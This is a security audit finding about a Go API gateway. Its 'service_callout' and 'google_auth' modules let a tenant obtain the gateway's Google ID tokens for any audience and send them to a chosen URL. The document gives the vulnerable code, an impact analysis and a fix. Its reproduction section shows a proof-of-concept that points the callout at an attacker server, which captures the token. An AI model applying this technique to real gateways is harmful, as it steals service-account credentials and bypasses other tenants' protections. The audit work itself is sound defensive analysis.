# POL-02: `service_callout` and `google_auth` send the gateway's ID token for any audience to any URL

| Field | Detail |
|---|---|
| Severity | High |
| Confidence | Confirmed (reproduced) |
| Component | service_callout, google_auth |
| Location | `modules/apigeecompat/service_callout.go:80-93`, `service_callout.go:133-139`, `google_auth.go:50-57`, `google_auth.go:91-97` |
| Affects | master, fix/preflow-scope, #10, #11 |
| Attacker | tenant with deploy rights, or bundle author |
| CWE | CWE-522 Insufficiently Protected Credentials |
| Status | Fixed on security/fixes (audience bound to the destination host over HTTPS; each audience owned by one project) |

## Summary
`audience` is a free string in a tenant's fragment and is not tied to the destination. `service_callout` mints a Google ID token for that audience with the gateway's service account and attaches it to a request to `target_url`, which can be any host. A tenant can set `audience` to another tenant's private Cloud Run URL (or the gateway's own `/deploy` audience) and `target_url` to a server it controls, and receive a token that authenticates as the gateway to that service. `google_auth` + `reverse_proxy` does the same.

## Details
```go
// service_callout.go:133-139
if s.tokenSource != nil {
    tok, err := s.tokenSource.Token()
    ...
    req.Header.Set("Authorization", "Bearer "+tok.AccessToken)
}
resp, err := s.client.Do(req)   // req URL = tenant-chosen target_url
```
Provision only checks that `target_url` starts with `http://` or `https://` (`service_callout.go:65-69`). No check that the URL host matches the audience, no allowlist of audiences per tenant. `google_auth` sets the header on the inbound request, which the following `reverse_proxy` (also tenant-chosen) forwards. Plain `http://` targets are allowed, so the token also goes out unencrypted.

This is independent of SRV-01: even if fragments are restricted to `apigeecompat` handlers, both modules would be on the allowlist and keep this behaviour.

## Reproduction
Overlay test `TestPOC_CalloutAudience` (`scratchpad/review-POL/poc_test.go`), with `newIDTokenSource` replaced by a stub that records the audience:
```
s := &ServiceCallout{TargetURL: attackerSrv.URL + "/collect", Audience: "https://payments-internal.example.com"}
=> minted aud="https://payments-internal.example.com"; attacker server received Authorization="Bearer token-for-https://payments-internal.example.com"
```
Real ADC token minting was not run.

## Impact
A tenant gets bearer tokens for the gateway's service account, valid for one hour, for any audience. Any Cloud Run service or IAP/OIDC-protected backend that trusts the gateway SA (other tenants' private backends invoked through `google_auth`, the deploy server if the gateway SA is ever allowlisted) can be called directly, bypassing every gateway policy in front of it.

## Recommendation
Bind the audience to the destination: require `audience` to equal the scheme+host of `target_url` / the `reverse_proxy` upstream (Cloud Run's audience is the service URL), or derive it and drop the free field. Refuse `http://` when an audience is set. Optionally keep a per-tenant allowlist of audiences in deploy-server validation. Regression test: Provision fails for `target_url https://a.example.com` with `audience https://b.example.com`, and for an `http://` target with an audience.
